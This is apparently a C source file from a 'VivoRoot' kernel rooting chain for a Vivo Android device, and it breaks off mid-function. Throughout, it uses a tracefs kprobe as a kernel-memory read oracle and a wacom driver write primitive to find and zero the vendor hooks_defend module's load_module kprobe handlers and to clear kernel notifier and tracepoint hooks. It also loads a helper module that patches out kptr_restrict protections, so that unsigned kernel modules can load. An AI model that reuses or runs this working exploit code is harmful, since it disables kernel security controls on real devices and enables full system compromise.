/*
 * VivoRoot 99491 vendor gate handling (clean-room, MIT).
 *
 * Runs inside the wacom-native parent process after its SELinux permissive
 * window is open and after vr.ko tracepoint funcs were neutralised.  Uses:
 *   - the parent's oracle-gated wacom write primitive for every kernel store;
 *   - a dedicated tracefs kprobe (event name vr_rd, filtered by comm where
 *     supported) for read-back verification and module gate-table discovery.
 *
 * No closed-source helper binaries, no module list pointer guesswork and no
 * blind gate writes: the kh_in_ret table must pass plausibility checks before
 * being written and must read back open before the chain continues.
 */
#include "wacom.h"
#include <ctype.h>

static int g_probe_installed;

static int canonical_ptr(unsigned long long p)
{
    return p != 0 && p != ~0ULL && (p >> 48) == 0xffffULL;
}

static void remove_probe(void)
{
    (void)wr_file(TRACE "/events/kprobes/vr_rd/enable", "0\n");
    (void)wr_file(TRACE "/kprobe_events", "-:kprobes/vr_rd\n");
    (void)wr_file(TRACE "/kprobe_events", "-:vr_rd\n");
}

void gate_cleanup_kprobe(void)
{
    (void)wr_file(TRACE "/tracing_on", "0\n");
    remove_probe();
    (void)wr_file(TRACE "/trace", "\n");
    g_probe_installed = 0;
}

static int probe_begin(void)
{
    char filt[64];

    prctl(PR_SET_NAME, "vr_rd_client", 0, 0, 0);
    (void)wr_file(TRACE "/tracing_on", "0\n");
    remove_probe();
    if (wr_file(TRACE "/kprobe_events",
                "p:vr_rd do_sys_openat2 p=$arg2 v=+0($arg2):x64\n") != 0) {
        wlog("[gate] cannot register vr_rd kprobe; refusing blind gate writes\n");
        return -1;
    }
    snprintf(filt, sizeof(filt), "comm == \"vr_rd_client\"\n");
    (void)wr_file(TRACE "/events/kprobes/vr_rd/filter", filt);
    if (wr_file(TRACE "/events/kprobes/vr_rd/enable", "1\n") != 0) {
        remove_probe();
        wlog("[gate] cannot enable vr_rd kprobe\n");
        return -1;
    }
    g_probe_installed = 1;
    return 0;
}

static int parse_kv_hex(const char *s, const char *key, unsigned long long *out)
{
    const char *p = strstr(s, key);
    char *end = NULL;
    unsigned long long v;

    if (!p) return 0;
    p += strlen(key);
    if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) p += 2;
    if (!isxdigit((unsigned char)*p)) return 0;
    v = strtoull(p, &end, 16);
    if (end == p) return 0;
    *out = v;
    return 1;
}

/* Read n qwords; out[] receives values and got[] is 1 where actually read. */
static int kread_qwords(const unsigned long long *addrs, int n,
                        unsigned long long *out, unsigned char *got)
{
    const int chunk = 128;
    char *text = NULL;

    if (n <= 0) return -1;
    text = (char *)malloc(8u << 20);
    if (!text) return -1;

    for (int base = 0; base < n; base += chunk) {
        int cnt = n - base < chunk ? n - base : chunk;

        for (int attempt = 0; attempt < 3; attempt++) {
            int missing = 0;
            for (int j = 0; j < cnt; j++) if (!got[base + j]) missing++;
            if (missing == 0) break;

            (void)wr_file(TRACE "/tracing_on", "0\n");
            (void)wr_file(TRACE "/trace", "\n");
            (void)wr_file(TRACE "/tracing_on", "1\n");
            for (int i = 0; i < cnt; i++) {
                int idx = base + i;
                if (got[idx]) continue;
                unsigned long long a = addrs[idx];
                long r = syscall(SYS_openat, AT_FDCWD, (const void *)(uintptr_t)a,
                                 O_RDONLY | O_NONBLOCK | O_CLOEXEC, 0);
                if (r >= 0) close((int)r);
            }
            usleep(40000);
            (void)wr_file(TRACE "/tracing_on", "0\n");

            size_t used = 0;
            int fd = open(TRACE "/trace", O_RDONLY | O_CLOEXEC);
            if (fd < 0) {
                free(text);
                return -1;
            }
            while (used + 65536 < (8u << 20)) {
                ssize_t r = read(fd, text + used, 65536);
                if (r <= 0) break;
                used += (size_t)r;
            }
            close(fd);
            text[used] = 0;

            char *line = text;
            while (line && *line) {
                char *nl = strchr(line, '\n');
                if (nl) *nl = 0;
                if (strstr(line, "vr_rd:")) {
                    unsigned long long p = 0, v = 0;
                    if (parse_kv_hex(line, "p=", &p) && parse_kv_hex(line, "v=", &v)) {
                        for (int j = 0; j < cnt; j++) {
                            int idx = base + j;
                            if (!got[idx] && addrs[idx] == p) {
                                out[idx] = v;
                                got[idx] = 1;
                            }
                        }
                    }
                }
                line = nl ? nl + 1 : NULL;
            }
        }
    }
    free(text);
    return 0;
}

static int read_bytes(unsigned long long addr, unsigned char *dst, int len)
{
    if (len <= 0 || len > 65536) return -1;
    int nq = (len + 7) / 8;
    unsigned long long *qa = calloc((size_t)nq, 8);
    unsigned long long *qv = calloc((size_t)nq, 8);
    unsigned char *got = calloc((size_t)nq, 1);
    int rc = -1;

    if (!qa || !qv || !got) goto out;
    for (int i = 0; i < nq; i++) qa[i] = addr + (unsigned long long)i * 8ULL;
    if (kread_qwords(qa, nq, qv, got) != 0) goto out;
    for (int i = 0; i < nq; i++) {
        if (!got[i]) goto out;
        int copy = (len - i * 8) < 8 ? (len - i * 8) : 8;
        memcpy(dst + i * 8, &qv[i], (size_t)copy);
    }
    rc = 0;
out:
    free(qa); free(qv); free(got);
    return rc;
}

static int read_qword(unsigned long long addr, unsigned long long *val)
{
    unsigned char got = 0;
    unsigned long long out = 0;

    if (kread_qwords(&addr, 1, &out, &got) != 0 || !got) return -1;
    *val = out;
    return 0;
}

static int selinux_is_permissive(void)
{
    char b[8] = "";

    if (rd_file("/sys/fs/selinux/enforce", b, sizeof(b)) != 0) return 0;
    return b[0] == '0';
}

static int find_hook_module(unsigned long long *base_out, unsigned long long *size_out)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[1024];

    if (!f) return -1;
    while (fgets(line, sizeof(line), f)) {
        char name[128], deps[256], st[32];
        unsigned size = 0, nfields = 0;
        unsigned long refc = 0;
        unsigned long long base = 0;

        if (strncmp(line, "hooks_defend ", 13) != 0) continue;
        nfields = (unsigned)sscanf(line, "%127s %u %lu %255s %31s %llx",
                                   name, &size, &refc, deps, st, &base);
        if (nfields >= 6 && size > 0) {
            *base_out = base;
            *size_out = (unsigned long long)size;
            fclose(f);
            return 0;
        }
    }
    fclose(f);
    return -1;
}

static int gate_open_pred(const unsigned char *s, unsigned idx_rel, unsigned len)
{
    if (s[0] != 5) return 0;
    for (unsigned i = 0; i < len; i++)
        if (s[idx_rel + i] != 0) return 0;
    return 1;
}

static int gate_plausible(const unsigned char *s, unsigned idx_rel, unsigned len)
{
    for (unsigned i = 0; i < len; i++)
        if (s[i] >= 0x40) return 0;
    for (unsigned i = 0; i < len; i++)
        if (s[idx_rel + i] > len - 1) return 0;
    (void)idx_rel;
    return 1;
}

static int idx_is_perm(const unsigned char *idx, unsigned len)
{
    unsigned seen = 0;

    for (unsigned i = 0; i < len; i++) {
        if (idx[i] >= len) return 0;
        unsigned bit = 1u << idx[i];
        if (seen & bit) return 0;
        seen |= bit;
    }
    return 1;
}

static long locate_gate_table(unsigned long long base, unsigned long long core_size)
{
    unsigned long long hint = g_p.gate_strtab_hint;

    /* Prefer the known build hint when it already holds a plausible table. */
    if (hint > 0 && base + hint + 40 > base) {
        unsigned char b[48];
        if (read_bytes(base + hint, b, 48) == 0) {
            const unsigned char *s = b;
            if (gate_open_pred(s, g_p.gate_idx_rel_off, 14) ||
                (gate_plausible(s, g_p.gate_idx_rel_off, 14) && idx_is_perm(s + g_p.gate_idx_rel_off, 14))) {
                wlog("[gate] table matches hint offset 0x%llx\n", hint);
                return (long)hint;
            }
            wlog("[gate] hint offset bytes strtab0=%u idx0=%u (will scan)\n",
                 s[0], s[g_p.gate_idx_rel_off]);
        }
    }

    /* Fallback: scan module core memory for a 14-byte index permutation table. */
    if (core_size < 0x2000 || core_size > 0x40000) {
        wlog("[gate] implausible core size 0x%llx for scan\n", core_size);
        return -1;
    }
    int total = (int)core_size;
    int nq = (total + 7) / 8;
    unsigned long long *qa = calloc((size_t)nq, 8);
    unsigned long long *qv = calloc((size_t)nq, 8);
    unsigned char *got = calloc((size_t)nq, 1);
    unsigned char *mem = calloc((size_t)nq, 8);
    long found = -1;
    int nfound = 0;

    if (!qa || !qv || !got || !mem) goto out;
    for (int i = 0; i < nq; i++) qa[i] = base + (unsigned long long)i * 8ULL;
    /* kread_qwords internally chunks into 128-qword batches. */
    if (kread_qwords(qa, nq, qv, got) != 0) goto out;
    for (int i = 0; i < nq; i++) {
        if (!got[i]) { wlog("[gate] core read gap at 0x%x\n", i * 8); goto out; }
        memcpy(mem + (size_t)i * 8, &qv[i], 8);
    }
    for (int i = 0; i + 28 <= total; i++) {
        const unsigned char *s = mem + i;
        int nz = 0;
        for (int j = 0; j < 14; j++) if (s[j] != 0) nz++;
        if (nz < 2) continue;
        if (!gate_plausible(s, 14, 14)) continue;
        if (!idx_is_perm(s + 14, 14)) continue;
        found = i;
        nfound++;
    }
out:
    free(qa); free(qv); free(got); free(mem);
    if (nfound != 1) {
        wlog("[gate] signature scan found %d candidate(s); refusing\n", nfound);
        return -1;
    }
    wlog("[gate] gate table located by signature at core+0x%lx\n", found);
    return found;
}

static unsigned long long g_lm_pre[64];
static int g_lm_pre_n;

static int disarm_load_module_kprobes(unsigned long long slide, int spray)
{
    unsigned long long lm = g_p.sym_load_module + slide;
    unsigned long long kt = g_p.sym_kprobe_table + slide;
    unsigned long long aggr = g_p.sym_aggr_pre_handler + slide;
    unsigned long long kret = g_p.sym_pre_handler_kretprobe + slide;
    unsigned long long queue[2048];
    int qh = 0, qt = 0;
    unsigned long long *seen = calloc(2048, 8);
    int nseen = 0;
    unsigned long long *targets = calloc(64, 8);
    int ntargets = 0;

    if (!seen || !targets) goto done;
    if (g_p.sym_kprobe_table == 0 || g_p.sym_load_module == 0) goto done;

    unsigned long long heads[64], hv[64];
    unsigned char hg[64];
    for (int i = 0; i < 64; i++) heads[i] = kt + (unsigned long long)i * 8ULL;
    if (kread_qwords(heads, 64, hv, hg) != 0) goto done;
    for (int i = 0; i < 64; i++) {
        if (hg[i] && canonical_ptr(hv[i]) && qt < 2048)
            queue[qt++] = hv[i] - (unsigned long long)g_p.kp_hlist_off;
    }

    while (qh < qt && nseen < 1500) {
        unsigned long long cur = queue[qh++];
        int dup = 0;
        for (int s = 0; s < nseen; s++) if (seen[s] == cur) { dup = 1; break; }
        if (dup) continue;
        seen[nseen++] = cur;
        if (!canonical_ptr(cur)) continue;

        unsigned long long fa[4], fv[4];
        unsigned char fg[4];
        fa[0] = cur + g_p.kp_addr_off;
        fa[1] = cur + g_p.kp_pre_off;
        fa[2] = cur + g_p.kp_hlist_off;
        fa[3] = cur + g_p.kp_list_off;
        if (kread_qwords(fa, 4, fv, fg) != 0 || !fg[0] || !fg[1]) continue;
        unsigned long long addr = fv[0], pre = fv[1];
        if (fg[2] && canonical_ptr(fv[2]) && qt < 2048)
            queue[qt++] = fv[2] - (unsigned long long)g_p.kp_hlist_off;
        if (fg[3] && canonical_ptr(fv[3]) && qt < 2048)
            queue[qt++] = fv[3] - (unsigned long long)g_p.kp_list_off;

        if (addr == lm && pre != 0 && pre != aggr && pre != kret) {
            unsigned long long target = cur + g_p.kp_pre_off;
            int known = 0;
            for (int t = 0; t < ntargets; t++) if (targets[t] == target) known = 1;
            if (!known && ntargets < 64) targets[ntargets++] = target;
            int seen_pre = 0;
            for (int t = 0; t < g_lm_pre_n; t++) if (g_lm_pre[t] == pre) seen_pre = 1;
            if (!seen_pre && g_lm_pre_n < 64) g_lm_pre[g_lm_pre_n++] = pre;
        }
    }

    if (ntargets > 0) {
        wlog("[gate] disarming %d load_module kprobe pre_handler(s)\n", ntargets);
        for (int i = 0; i < ntargets; i++)
            (void)write_store_retry(targets[i], 1, spray, "gate.kp");
        int cleared = 0;
        for (int i = 0; i < ntargets; i++) {
            unsigned long long v = 1;
            if (read_qword(targets[i], &v) == 0 && v == 0) cleared++;
        }
        wlog("[gate] disarm verified %d/%d pre_handler zeroed\n", cleared, ntargets);
    } else {
        wlog("[gate] no extra load_module kprobe pre_handler found\n");
    }
done:
    free(seen); free(targets);
    return 0;
}

long long finit_module_file(const char *path, const char *params)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);

    if (fd < 0) {
        wlog("[load] open %s failed errno=%d\n", path, errno);
        return -errno;
    }
    errno = 0;
    long r = syscall(SYS_finit_module, fd, params ? params : "", 0);
    int e = errno;
    close(fd);
    wlog("[load] finit_module(%s, \"%s\") r=%ld errno=%d (%s)\n", path, params ? params : "", r, e, strerror(e));
    return r == 0 ? 0 : -e;
}

/* Non-destructive module-load gate probe: feed 256 bytes of 0x41 to init_module.
 * EPERM (1) means vendor/LSM module gate vetoed the syscall before ELF parsing;
 * ENOEXEC (8) means the syscall reached the module loader (gate open). */
static int gate_module_probe_errno(void)
{
    unsigned char junk[256];
    for (int i = 0; i < 256; i++) junk[i] = 0x41;
    errno = 0;
    long r = syscall(SYS_init_module, junk, (unsigned long)sizeof(junk), "");
    int e = errno;
    return r == 0 ? 0 : e;
}

static void feed_bsp_hash_file(const char *sha_bin)
{
    unsigned char d[32];
    int fd = open(sha_bin, O_RDONLY | O_CLOEXEC);
    ssize_t n = -1;
    if (fd < 0) {
        wlog("[gate] bsp sha file %s not readable errno=%d\n", sha_bin, errno);
        return;
    }
    n = read(fd, d, sizeof(d));
    close(fd);
    if (n != (ssize_t)sizeof(d)) return;

    (void)wr_file("/sys/kernel/bsp_security/khs_num", "1");
    int wf = open("/sys/kernel/bsp_security/write_hash", O_WRONLY | O_CLOEXEC);
    if (wf >= 0) {
        ssize_t w = write(wf, d, 32);
        close(wf);
        wlog("[gate] bsp_security write_hash fed w=%zd\n", w);
    } else {
        wlog("[gate] bsp_security write_hash open failed errno=%d (not present on build or denied)\n", errno);
    }
}

static void clear_mnb_and_tp(unsigned long long slide, int spray)
{
    unsigned long long nh = g_p.sym_module_notify_list + slide + g_p.mnb_head_off;
    for (int i = 0; i < 3; i++) {
        (void)write_store_retry(nh, 1, spray, "gate.nhle");
        unsigned long long v = 1;
        if (read_qword(nh, &v) == 0 && v == 0) {
            wlog("[gate] module_notify_list head=0 verified\n");
            break;
        }
    }
    unsigned long long tp_f = g_p.sym_tp_sys_exit + slide + g_p.tp_funcs;
    unsigned long long fv = 0;
    if (read_qword(tp_f, &fv) != 0 || fv != 0) {
        (void)write_store_retry(tp_f, 1, spray, "gate.tp");
        wlog("[gate] sys_exit funcs cleared (pre=%#llx)\n", fv);
    }
}

/* Locate the three hooks_defend kptr restore stores via BL + STR W0,[Xn] + B
 * fingerprint in module memory.  Never hardcodes module offsets: the exact
 * addresses must be three unique, tightly clustered and share the same w0. */
static int find_restore_sites(unsigned long long base, unsigned long long core_size,
                              unsigned long long addrs[3], unsigned int *w0_out)
{
    unsigned long long cands[64];
    unsigned int cw[64];
    int nc = 0;

    unsigned long long regions[24][2];
    int nreg = 0;
    if (canonical_ptr(base) && core_size >= 0x1000 && core_size <= 0x400000) {
        regions[nreg][0] = base;
        regions[nreg][1] = core_size + 0x4000ULL;
        nreg++;
    }
    for (int i = 0; i < g_lm_pre_n && nreg < 20; i++) {
        unsigned long long pre = g_lm_pre[i];
        if (!canonical_ptr(pre)) continue;
        unsigned long long p0 = pre & ~0xfffULL;
        if (p0 < 0x8000ULL) continue;
        regions[nreg][0] = p0 - 0x8000ULL;
        regions[nreg][1] = 0x10000ULL;
        nreg++;
    }
    if (nreg == 0) {
        wlog("[hd] no candidate memory region for hooks_defend text scan\n");
        return -1;
    }

    unsigned char buf[8192 + 32];
    for (int r = 0; r < nreg; r++) {
        unsigned long long rs = regions[r][0];
        unsigned long long rlen = regions[r][1];
        for (unsigned long long off = 0; off < rlen; off += 8192) {
            unsigned long long start = rs + off - (off >= 16 ? 16 : 0);
            int lead = (int)(rs + off - start);
            int want = (int)((rlen - off) > 8192 ? 8192 : (rlen - off)) + lead + 16;
            if (want > 8192) want = 8192;
            if (read_bytes(start, buf, want) != 0) continue;
            for (int p = lead; p + 8 <= want - 16; p += 4) {
                unsigned int wp = u32le(buf, p - 4);
                unsigned int w0 = u32le(buf, p);
                unsigned int w1 = u32le(buf, p + 4);
                if ((wp & 0xfc000000u) != 0x94000000u) continue;
                if ((w0 & 0xffc00000u) != 0xb9000000u || (w0 & 31u) != 0) continue;
                if (((w0 >> 5) & 31u) == 31u) continue;
                if ((w1 & 0xfc000000u) != 0x14000000u) continue;
                unsigned long long a = start + (unsigned long long)p;
                int dup = 0;
                for (int k = 0; k < nc; k++) if (cands[k] == a) dup = 1;
                if (!dup && nc < 64) { cands[nc] = a; cw[nc] = w0; nc++; }
            }
        }
    }
    if (nc == 0) {
        wlog("[hd] no BL+STRW+B candidates found in module memory\n");
        return -1;
    }

    /* Pick the most frequent w0 instruction word (all 3 restore stores share it). */
    unsigned int best_w = 0;
    int best_cnt = 0;
    for (int i = 0; i < nc; i++) {
        int c = 0;
        for (int j = 0; j < nc; j++) if (cw[j] == cw[i]) c++;
        if (c > best_cnt) { best_cnt = c; best_w = cw[i]; }
    }
    unsigned long long sel[64];
    int ns = 0;
    for (int i = 0; i < nc; i++) if (cw[i] == best_w) sel[ns++] = cands[i];
    if (ns != 3) {
        wlog("[hd] expected exactly 3 matching stores, got %d (w0=%#x) -- refusing\n", ns, best_w);
        return -1;
    }
    /* Sort 3 addresses. */
    for (int i = 0; i < 3; i++)
        for (int j = i + 1; j < 3; j++)
            if (sel[j] < sel[i]) { unsigned long long t = sel[i]; sel[i] = sel[j]; sel[j] = t; }
    if (sel[2] - sel[0] > 0x1000ULL) {
        wlog("[hd] 3 stores span %#llx too wide -- refusing\n", sel[2] - sel[0]);
        return -1;
    }
    for (int i = 0; i < 3; i++) addrs[i] = sel[i];
    *w0_out = best_w;
    wlog("[hd] restore stores found: %#llx %#llx %#llx w0=%#x\n", addrs[0], addrs[1], addrs[2], best_w);
    return 0;
}

static int run_vrhd_helper(unsigned long long slide, const char *work_dir,
                           unsigned long long base, unsigned long long core_size)
{
    unsigned long long addrs[3];
    unsigned int w0 = 0;
    if (find_restore_sites(base, core_size, addrs, &w0) != 0)
        return -1;

    unsigned int insn0 = (w0 & ~31u) | 31u;
    if (insn0 == w0) {
        wlog("[hd] replacement instruction equals original -- refusing\n");
        return -1;
    }

    char path[512];
    snprintf(path, sizeof(path), "%s/hd.cfg", work_dir);
    char cfgbuf[128] = "";
    if (rd_file(path, cfgbuf, sizeof(cfgbuf)) != 0) {
        wlog("[hd] cannot read %s errno=%d\n", path, errno);
        return -1;
    }
    const char *p = strstr(cfgbuf, "cfg_off=");
    if (!p) return -1;
    long cfg_off = atol(p + 8);
    if (cfg_off < 0 || cfg_off > 16 * 1024 * 1024) return -1;

    unsigned char c[64];
    memset(c, 0, sizeof(c));
    unsigned int magic = 0x56485244u, count = 3;
    memcpy(c + 0, &magic, 4);
    memcpy(c + 4, &count, 4);
    unsigned long long kptr_rt = g_p.sym_kptr_restrict + slide;
    memcpy(c + 8, &kptr_rt, 8);
    for (int i = 0; i < 3; i++) {
        memcpy(c + 16 + i * 16 + 0, &addrs[i], 8);
        memcpy(c + 16 + i * 16 + 8, &w0, 4);
        memcpy(c + 16 + i * 16 + 12, &insn0, 4);
    }

    snprintf(path, sizeof(path), "%s/hd_bound.ko", work_dir);
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0) {
        wlog("[hd] open %s for config write failed errno=%d\n", path, errno);
        return -1;
    }
    ssize_t w = pwrite(fd, c, sizeof(c), (off_t)cfg_off);
    close(fd);
    if (w != (ssize_t)sizeof(c)) {
        wlog("[hd] pwrite cfg short write w=%zd\n", w);
        return -1;
    }

    snprintf(path, sizeof(path), "%s/hd.sha.bin", work_dir);
    feed_bsp_hash_file(path);

    snprintf(path, sizeof(path), "%s/hd_bound.ko", work_dir);
    int lrc = load_ko_preferred(path, "", 1);
    if (lrc != 0) {
        wlog("[hd] vrhd helper load failed rc=%d\n", lrc);
        return -1;
    }

    /* Read back patched instructions and kptr_restrict. */
    int verified = 0;
    for (int i = 0; i < 3; i++) {
        unsigned char b[8];
        if (read_bytes(addrs[i], b, 8) == 0 && u32le(b, 0) == insn0) verified++;
    }
    long kp = rd_num("/proc/sys/kernel/kptr_restrict");
    wlog("[hd] post-load verified sites=%d/3 kptr_restrict=%ld\n", verified, kp);
    return verified == 3 ? 0 : -1;
}

static unsigned long long hash64_fast(unsigned long long v)
{
    return (v * 0x61C8864680B583EBULL) >> 58;
}

static unsigned int hash32_gen(unsigned int v)
{
    return v * 0x61C88647u;
}

static unsigned long long hash64_fold(unsigned long long v)
{
    unsigned int lo = (unsigned int)v;
    unsigned int hi = (unsigned int)(v >> 32);
    unsigned int x = lo ^ hash32_gen(hi);
    return (unsigned long long)(hash32_gen(x) >> 26);
}

static int collect_lm_slots_from_bucket(unsigned long long slide,
                                        unsigned long long lm,
                                        unsigned int bucket,
                                        unsigned long long *slots,
                                        int maxslots, int *nslots)
{
    unsigned long long kt = g_p.sym_kprobe_table + slide;
    unsigned long long head = 0, cur;

    if (read_qword(kt + (unsigned long long)bucket * 8ULL, &head) != 0) {
        wlog("[kp] bucket %u head read failed\n", bucket);
        return -1;
    }
    wlog("[kp] bucket %u head=%#llx\n", bucket, head);
    if (!canonical_ptr(head)) return 0;

    cur = head;
    for (int i = 0; i < 8 && canonical_ptr(cur); i++) {
        unsigned long long addr = 0, pre = 0, next = 0, listn = 0;

        if (read_qword(cur + 0x28, &addr) != 0 ||
            read_qword(cur + 0x40, &pre) != 0 ||
            read_qword(cur + 0x0, &next) != 0) {
            wlog("[kp] bucket %u node %#llx read failed\n", bucket, cur);
            break;
        }
        wlog("[kp] bucket %u node %#llx addr=%#llx pre=%#llx\n",
             bucket, cur, addr, pre);
        if (addr == lm && pre != 0 &&
            pre != g_p.sym_aggr_pre_handler + slide &&
            pre != g_p.sym_pre_handler_kretprobe + slide) {
            if (*nslots < maxslots) slots[(*nslots)++] = cur + 0x40;
        }
        if (read_qword(cur + 0x10, &listn) == 0 && canonical_ptr(listn) &&
            listn != cur + 0x10) {
            unsigned long long child = listn - 0x10;
            for (int k = 0; k < 16 && canonical_ptr(child); k++) {
                unsigned long long caddr = 0, cpre = 0, cnext = 0;

                if (read_qword(child + 0x28, &caddr) != 0 ||
                    read_qword(child + 0x40, &cpre) != 0) break;
                wlog("[kp] bucket %u child %#llx addr=%#llx pre=%#llx\n",
                     bucket, child, caddr, cpre);
                if (caddr == lm && cpre != 0 &&
                    cpre != g_p.sym_aggr_pre_handler + slide &&
                    cpre != g_p.sym_pre_handler_kretprobe + slide) {
                    if (*nslots < maxslots) slots[(*nslots)++] = child + 0x40;
                }
                if (read_qword(child + 0x10, &cnext) != 0) break;
                if (cnext == listn) break;
                child = cnext - 0x10;
            }
        }
        cur = next;
    }
    return 0;
}

static int disarm_lm_kprobe_by_bucket(unsigned long long slide, int spray)
{
    unsigned long long lm = g_p.sym_load_module + slide;
    unsigned long long slots[8];
    int nslots = 0;
    unsigned int buckets[6];
    int nb = 0;

    if (g_p.sym_kprobe_table == 0 || g_p.sym_load_module == 0) return -1;
    wlog("[kp] lm=%#llx kprobe_table=%#llx\n", lm, g_p.sym_kprobe_table + slide);
    buckets[nb++] = (unsigned int)hash64_fast(lm);
    buckets[nb++] = (unsigned int)hash64_fold(lm);
    buckets[nb++] = (unsigned int)(hash32_gen((unsigned int)lm) >> 26);
    for (int i = 0; i < nb; i++) {
        int dup = 0;
        for (int j = 0; j < i; j++) if (buckets[j] == buckets[i]) dup = 1;
        if (dup) continue;
        (void)collect_lm_slots_from_bucket(slide, lm, buckets[i], slots, 8, &nslots);
    }
    if (nslots == 0) {
        wlog("[kp] no load_module kprobe slot found in candidate buckets\n");
        return -1;
    }
    wlog("[kp] found %d load_module kprobe pre_handler slot(s)\n", nslots);
    int ok = 0;
    for (int i = 0; i < nslots; i++) {
        unsigned long long cur = 1;
        if (read_qword(slots[i], &cur) == 0)
            wlog("[kp] slot %d @%#llx pre=%#llx\n", i, slots[i], cur);
        if (write_store_retry(slots[i], 1, spray, "gate.lm_pre") == 0) {
            unsigned long long rb = 1;
            if (read_qword(slots[i], &rb) == 0 && rb == 0) ok++;
        }
    }
    wlog("[kp] neutralised %d/%d load_module pre_handler(s)\n", ok, nslots);
    return ok == nslots ? 0 : -1;
}

static int read_cstr_kernel(unsigned long long addr, char *out, int max)
{
    unsigned char buf[64];

    if (max <= 0 || max > (int)sizeof(buf)) return -1;
    if (read_bytes(addr, buf, max) != 0) return -1;
    int i;
    for (i = 0; i < max; i++) {
        out[i] = (char)buf[i];
        if (!buf[i]) return 0;
    }
    out[max - 1] = 0;
    return 0;
}

/* Walk the kernel `modules` list, find hooks_defend and read its section
 * addresses (.text / .bss) from module->sect_attrs.  Independent of
 * kptr_restrict and of kprobe_table visibility. */
static int find_hooks_defend_sections(unsigned long long slide,
                                      unsigned long long *text_out,
                                      unsigned long long *bss_out)
{
    unsigned long long head, next = 0;

    *text_out = 0;
    *bss_out = 0;
    if (g_p.sym_modules == 0) {
        wlog("[hd] sym_modules missing from profile\n");
        return -1;
    }
    head = g_p.sym_modules + slide;
    if (read_qword(head, &next) != 0) {
        wlog("[hd] cannot read modules list head\n");
        return -1;
    }
    for (int i = 0; i < 512; i++) {
        if (next == head) break;
        if (!canonical_ptr(next)) {
            wlog("[hd] modules list bad node %#llx at %d\n", next, i);
            return -1;
        }
        unsigned long long mod = next - 0x8ULL;
        char nm[64] = "";
        if (read_cstr_kernel(mod + 0x18, nm, 56) != 0) {
            wlog("[hd] module name unreadable at mod=%#llx\n", mod);
            return -1;
        }
        if (strcmp(nm, "hooks_defend") == 0) {
            unsigned long long base = 0, sa = 0;
            unsigned char nb[8];
            if (read_qword(mod + 0x180, &base) != 0 ||
                read_qword(mod + 0x2e8, &sa) != 0) {
                wlog("[hd] hooks_defend layout/sect_attrs unreadable\n");
                return -1;
            }
            wlog("[hd] found hooks_defend mod=%#llx core_base=%#llx sect_attrs=%#llx\n",
                 mod, base, sa);
            if (!canonical_ptr(base) || !canonical_ptr(sa)) return -1;
            if (read_bytes(sa + 0x28, nb, 4) != 0) return -1;
            unsigned int ns = u32le(nb, 0);
            if (ns == 0 || ns > 64) {
                wlog("[hd] implausible nsections=%u\n", ns);
                return -1;
            }
            for (unsigned int k = 0; k < ns; k++) {
                unsigned long long attr = sa + 0x30ULL + (unsigned long long)k * 0x48ULL;
                unsigned long long namep = 0, addr = 0;
                char sn[40] = "";

                if (read_qword(attr, &namep) != 0 ||
                    read_qword(attr + 0x40, &addr) != 0) return -1;
                if (canonical_ptr(namep)) (void)read_cstr_kernel(namep, sn, 39);
                wlog("[hd] sect %u %s=%#llx\n", k, sn, addr);
                if (strcmp(sn, ".text") == 0) *text_out = addr;
                if (strcmp(sn, ".bss") == 0) *bss_out = addr;
            }
            return (*bss_out != 0) ? 0 : -1;
        }
        unsigned long long nxt = 0;
        if (read_qword(mod + 0x8, &nxt) != 0) {
            wlog("[hd] module list next unreadable at mod=%#llx\n", mod);
            return -1;
        }
        next = nxt;
    }
    wlog("[hd] hooks_defend not found in modules list\n");
    return -1;
}

/* Neutralise hooks_defend's own load_module kprobe pre_handler at
 * hooks_defend .bss+0xc8 (struct kprobe), field pre_handler @ +0x40.
 * The pre_handler otherwise forces load_module() to return -EPERM for any
 * module not on its 817-entry hash allowlist. */
static int disarm_hooks_defend_load_module(unsigned long long slide, int spray,
                                           int *found, unsigned long long *text_out,
                                           unsigned long long *bss_out)
{
    if (!*found) {
        if (find_hooks_defend_sections(slide, text_out, bss_out) != 0) return -1;
        *found = 1;
    }
    unsigned long long slot = *bss_out + 0xc8ULL + 0x40ULL;
    unsigned long long pre = 0;

    if (read_qword(slot, &pre) != 0) {
        wlog("[hd] cannot read load_module kprobe pre_handler at %#llx\n", slot);
        return -1;
    }
    wlog("[hd] load_module kprobe @%#llx pre=%#llx expected=%#llx\n",
         *bss_out + 0xc8ULL, pre, *text_out + 0x1eb8ULL);
    if (pre == 0) {
        wlog("[hd] load_module kprobe pre_handler already zero\n");
        return 0;
    }
    if (write_store_retry(slot, 1, spray, "gate.hd_kp_pre") != 0) {
        wlog("[hd] failed to zero load_module pre_handler\n");
        return -1;
    }
    unsigned long long rb = 1;
    if (read_qword(slot, &rb) == 0 && rb == 0) {
        wlog("[hd] load_module kprobe pre_handler zeroed and verified\n");
        return 0;
    }
    wlog("[hd] pre_handler read-back failed (%#llx)\n", rb);
    return -1;
}

int gate_open_all(unsigned long long slide, int spray, const char *work_dir)
{
    int rc = -1;
    unsigned long long base = 0, mod_size = 0, core_size = 0;
    int probe_fd_owned = 0;

    if (!selinux_is_permissive()) {
        wlog("[gate] refusing gate step: SELinux is not Permissive\n");
        return -1;
    }

    /* Open the tracefs kprobe read-back channel first (in permissive window). */
    if (probe_begin() != 0) return -1;
    probe_fd_owned = 1;
    (void)probe_fd_owned;

    if (find_hook_module(&base, &mod_size) == 0 && canonical_ptr(base)) {
        long cs = rd_num("/sys/module/hooks_defend/coresize");
        core_size = cs > 0 ? (unsigned long long)cs : mod_size;
        wlog("[gate] hooks_defend base=0x%llx size=0x%llx core=0x%llx\n", base, mod_size, core_size);
    } else {
        base = 0;
        core_size = 0;
        wlog("[gate] hooks_defend base masked or absent in /proc/modules; using kprobe anchors\n");
    }

    /* Try to open the module-load gate over several rounds, then verify by
     * effect with the harmless init_module probe (errno != EPERM). */
    int gate_open = 0;
    for (int round = 0; round < 4 && !gate_open; round++) {
        if (round > 0) usleep(300000);
        clear_mnb_and_tp(slide, spray);
        (void)disarm_lm_kprobe_by_bucket(slide, spray);

        /* kh_in_ret table opening is an auxiliary step; failure to locate its
         * signature no longer aborts once the syscall-level gate probe opens. */
        if (base && round < 2) {
            long off = locate_gate_table(base, core_size > 0 ? core_size : 0x20000);
            if (off >= 0) {
                unsigned long long strtab_addr = base + (unsigned long long)off;
                unsigned long long idx_addr = strtab_addr + g_p.gate_idx_rel_off;
                (void)write_store_retry(idx_addr, 1, spray, "gate.idx0");
